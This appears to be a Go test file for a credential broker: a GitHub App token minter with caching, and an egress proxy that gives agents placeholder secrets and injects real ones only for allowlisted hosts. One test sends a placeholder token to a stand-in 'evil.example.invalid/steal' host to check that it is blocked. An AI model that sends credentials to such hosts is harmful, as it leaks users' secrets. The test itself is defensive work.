package broker

import (
	"context"
	"crypto"
	"crypto/rand"
	"crypto/rsa"
	"crypto/sha256"
	"crypto/x509"
	"encoding/base64"
	"encoding/json"
	"encoding/pem"
	"net/http"
	"net/http/httptest"
	"net/url"
	"strconv"
	"strings"
	"sync/atomic"
	"testing"
	"time"
)

func generateTestRSAKeyPEM(t *testing.T) (*rsa.PrivateKey, []byte) {
	t.Helper()
	key, err := rsa.GenerateKey(rand.Reader, 2048)
	if err != nil {
		t.Fatalf("GenerateKey: %v", err)
	}
	pemBytes := pem.EncodeToMemory(&pem.Block{
		Type:  "RSA PRIVATE KEY",
		Bytes: x509.MarshalPKCS1PrivateKey(key),
	})
	return key, pemBytes
}

func TestGitHubAppMinterJWTAndCaching(t *testing.T) {
	priv, pemBytes := generateTestRSAKeyPEM(t)
	now := time.Date(2026, 12, 18, 12, 0, 0, 0, time.UTC)
	var calls atomic.Int32

	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		calls.Add(1)
		if r.Method != http.MethodPost {
			t.Errorf("method = %s, want POST", r.Method)
		}
		if r.URL.Path != "/app/installations/99999/access_tokens" {
			t.Errorf("path = %s, want /app/installations/99999/access_tokens", r.URL.Path)
		}

		// Cryptographically verify RS256 JWT signature and claims.
		auth := strings.TrimPrefix(r.Header.Get("Authorization"), "Bearer ")
		parts := strings.Split(auth, ".")
		if len(parts) != 3 {
			t.Fatalf("invalid JWT parts: %d", len(parts))
		}
		signingInput := parts[0] + "." + parts[1]
		sig, err := base64.RawURLEncoding.DecodeString(parts[2])
		if err != nil {
			t.Fatalf("decode JWT sig: %v", err)
		}
		digest := sha256.Sum256([]byte(signingInput))
		if err := rsa.VerifyPKCS1v15(&priv.PublicKey, crypto.SHA256, digest[:], sig); err != nil {
			t.Fatalf("RS256 signature verification failed: %v", err)
		}
		claimsRaw, _ := base64.RawURLEncoding.DecodeString(parts[1])
		var claims struct {
			Iss string `json:"iss"`
			Iat int64  `json:"iat"`
			Exp int64  `json:"exp"`
		}
		if err := json.Unmarshal(claimsRaw, &claims); err != nil {
			t.Fatalf("unmarshal claims: %v", err)
		}
		if claims.Iss != "12345" {
			t.Errorf("iss = %q, want 12345", claims.Iss)
		}
		if claims.Exp-claims.Iat > 600 {
			t.Errorf("JWT lifetime %ds exceeds GitHub 600s max", claims.Exp-claims.Iat)
		}

		var body struct {
			Repositories []string          `json:"repositories"`
			Permissions  map[string]string `json:"permissions"`
		}
		if err := json.NewDecoder(r.Body).Decode(&body); err != nil {
			t.Fatalf("decode body: %v", err)
		}
		if len(body.Repositories) != 1 || body.Repositories[0] != "t3-gov" {
			t.Errorf("repositories = %v, want [t3-gov]", body.Repositories)
		}
		if body.Permissions["contents"] != "write" {
			t.Errorf("permissions = %v", body.Permissions)
		}

		w.WriteHeader(http.StatusCreated)
		_ = json.NewEncoder(w).Encode(map[string]any{
			"token":      "ghs_ephemeral_token_" + strconv.Itoa(int(calls.Load())),
			"expires_at": now.Add(time.Hour).Format(time.RFC3339),
		})
	}))
	defer srv.Close()

	minter, err := NewGitHubAppMinter(GitHubAppConfig{
		AppID:          "12345",
		InstallationID: "99999",
		PrivateKeyPEM:  pemBytes,
		APIBaseURL:     srv.URL,
		Now:            func() time.Time { return now },
	})
	if err != nil {
		t.Fatalf("NewGitHubAppMinter: %v", err)
	}

	ctx := context.Background()
	tok1, err := minter.MintGitToken(ctx, "vivekkhimani/t3-gov.git", time.Hour)
	if err != nil {
		t.Fatalf("MintGitToken #1: %v", err)
	}
	if tok1 != "ghs_ephemeral_token_1" {
		t.Fatalf("tok1 = %q", tok1)
	}

	// Second call within cache window must reuse cached token without hitting GitHub API.
	tok2, err := minter.MintGitToken(ctx, "t3-gov", time.Hour)
	if err != nil {
		t.Fatalf("MintGitToken #2: %v", err)
	}
	if tok2 != tok1 || calls.Load() != 1 {
		t.Fatalf("expected cache hit: tok2=%q calls=%d", tok2, calls.Load())
	}

	// Advance clock inside refresh margin (56m elapsed -> 4m remaining) -> must mint fresh token.
	now = now.Add(56 * time.Minute)
	tok3, err := minter.MintGitToken(ctx, "t3-gov", time.Hour)
	if err != nil {
		t.Fatalf("MintGitToken #3: %v", err)
	}
	if tok3 != "ghs_ephemeral_token_2" || calls.Load() != 2 {
		t.Fatalf("expected refresh: tok3=%q calls=%d", tok3, calls.Load())
	}

	cred := FormatGitCredential("github.com", tok3)
	if !strings.Contains(cred, "username=x-access-token\npassword="+tok3+"\n") {
		t.Fatalf("unexpected git credential output: %q", cred)
	}
}

func TestEgressProxyZeroSecretLeakAndAllowlist(t *testing.T) {
	const (
		realRegistrySecret = "super_real_registry_secret_98765"
		realLLMSecret      = "sk-real-openai-secret-12345"
	)

	var seenAuthHeader string
	upstream := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		seenAuthHeader = r.Header.Get("Authorization")
		w.WriteHeader(http.StatusOK)
		_, _ = w.Write([]byte("ok"))
	}))
	defer upstream.Close()

	upURL, err := url.Parse(upstream.URL)
	if err != nil {
		t.Fatalf("parse upstream URL: %v", err)
	}

	proxy, err := NewEgressProxy(EgressProxyConfig{
		DenyUnlistedHosts: true,
		Rules: []HostRule{
			{
				AllowedHost:  upURL.Hostname(),
				EnvVar:       "PRIVATE_REGISTRY_TOKEN",
				HeaderName:   "Authorization",
				HeaderPrefix: "Bearer ",
				RealSecret:   realRegistrySecret,
			},
			{
				AllowedHost:  "api.openai.com",
				EnvVar:       "OPENAI_API_KEY",
				HeaderName:   "Authorization",
				HeaderPrefix: "Bearer ",
				RealSecret:   realLLMSecret,
			},
		},
	})
	if err != nil {
		t.Fatalf("NewEgressProxy: %v", err)
	}

	ctx := context.Background()
	if startErr := proxy.Start(ctx); startErr != nil {
		t.Fatalf("Start: %v", startErr)
	}
	defer func() { _ = proxy.Close(ctx) }()

	// 1. Agent env MUST contain ZERO real secrets!
	env, err := proxy.EgressProxyEnv(ctx, WorktreeRef{Slug: "wt-auth", Branch: "feat/auth"})
	if err != nil {
		t.Fatalf("EgressProxyEnv: %v", err)
	}
	for k, v := range env {
		if strings.Contains(v, realRegistrySecret) || strings.Contains(v, realLLMSecret) {
			t.Fatalf("LEAK: real secret found in agent env %s=%q", k, v)
		}
	}
	dummyToken := env["PRIVATE_REGISTRY_TOKEN"]
	if !strings.HasPrefix(dummyToken, "t3gov_placeholder_") {
		t.Fatalf("expected placeholder token, got %q", dummyToken)
	}
	if env["HTTP_PROXY"] != proxy.URL() {
		t.Fatalf("HTTP_PROXY = %q, want %q", env["HTTP_PROXY"], proxy.URL())
	}

	proxyURLParsed, _ := url.Parse(proxy.URL())
	client := &http.Client{
		Transport: &http.Transport{
			Proxy: http.ProxyURL(proxyURLParsed),
		},
		Timeout: 5 * time.Second,
	}

	// 2. Request to allowlisted host with dummy placeholder must inject the real secret upstream.
	req, _ := http.NewRequestWithContext(ctx, http.MethodGet, upstream.URL+"/packages/pro", nil)
	req.Header.Set("Authorization", "Bearer "+dummyToken)
	resp, err := client.Do(req)
	if err != nil {
		t.Fatalf("allowlisted request failed: %v", err)
	}
	_ = resp.Body.Close()
	if resp.StatusCode != http.StatusOK {
		t.Fatalf("status = %d, want 200", resp.StatusCode)
	}
	if seenAuthHeader != "Bearer "+realRegistrySecret {
		t.Fatalf("upstream saw Authorization=%q, want real secret", seenAuthHeader)
	}

	// 3. Request to non-allowlisted host MUST be rejected with 403 and NEVER receive secrets.
	evilReq, _ := http.NewRequestWithContext(ctx, http.MethodGet, "http://evil.example.invalid/steal", nil)
	evilReq.Header.Set("Authorization", "Bearer "+dummyToken)
	evilResp, err := client.Do(evilReq)
	if err != nil {
		t.Fatalf("evil request transport error: %v", err)
	}
	_ = evilResp.Body.Close()
	if evilResp.StatusCode != http.StatusForbidden {
		t.Fatalf("evil host status = %d, want 403 Forbidden", evilResp.StatusCode)
	}
}

func TestEgressProxyZeroCertServiceReverseProxy(t *testing.T) {
	const realKey = "sk-real-zero-cert-key-555"

	var (
		seenAuth string
		seenPath string
	)
	upstream := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		seenAuth = r.Header.Get("Authorization")
		seenPath = r.URL.Path
		w.WriteHeader(http.StatusOK)
		_, _ = w.Write([]byte(`{"ok":true}`))
	}))
	defer upstream.Close()
	upURL, _ := url.Parse(upstream.URL)

	proxy, err := NewEgressProxy(EgressProxyConfig{
		DenyUnlistedHosts: true,
		Rules: []HostRule{
			{
				AllowedHost:    upURL.Hostname(),
				UpstreamScheme: upURL.Scheme,
				UpstreamAddr:   upURL.Host,
				ServicePrefix:  "openai",
				BaseURLEnvVar:  "OPENAI_BASE_URL",
				EnvVar:         "OPENAI_API_KEY",
				HeaderName:     "Authorization",
				HeaderPrefix:   "Bearer ",
				RealSecret:     realKey,
			},
		},
	})
	if err != nil {
		t.Fatalf("NewEgressProxy: %v", err)
	}
	ctx := context.Background()
	if startErr := proxy.Start(ctx); startErr != nil {
		t.Fatalf("Start: %v", startErr)
	}
	defer func() { _ = proxy.Close(ctx) }()

	env, err := proxy.EgressProxyEnv(ctx, WorktreeRef{Slug: "wt-1"})
	if err != nil {
		t.Fatalf("EgressProxyEnv: %v", err)
	}
	if strings.Contains(env["OPENAI_API_KEY"], realKey) {
		t.Fatalf("LEAK: real key found in OPENAI_API_KEY")
	}
	baseURL := env["OPENAI_BASE_URL"]
	if !strings.HasSuffix(baseURL, "/_svc/openai") {
		t.Fatalf("OPENAI_BASE_URL = %q, want /_svc/openai suffix", baseURL)
	}

	req, _ := http.NewRequestWithContext(ctx, http.MethodPost, baseURL+"/v1/responses", strings.NewReader(`{}`))
	req.Header.Set("Authorization", "Bearer "+env["OPENAI_API_KEY"])
	resp, err := (&http.Client{Timeout: 5 * time.Second}).Do(req)
	if err != nil {
		t.Fatalf("service reverse-proxy request failed: %v", err)
	}
	_ = resp.Body.Close()
	if resp.StatusCode != http.StatusOK || seenAuth != "Bearer "+realKey || seenPath != "/v1/responses" {
		t.Fatalf("status=%d seenAuth=%q seenPath=%q", resp.StatusCode, seenAuth, seenPath)
	}

	// Unknown service prefix must return 404.
	badReq, _ := http.NewRequestWithContext(ctx, http.MethodGet, proxy.URL()+"/_svc/unknown/v1", nil)
	badResp, err := (&http.Client{Timeout: 5 * time.Second}).Do(badReq)
	if err != nil {
		t.Fatalf("unknown service request error: %v", err)
	}
	_ = badResp.Body.Close()
	if badResp.StatusCode != http.StatusNotFound {
		t.Fatalf("unknown service status = %d, want 404", badResp.StatusCode)
	}
}
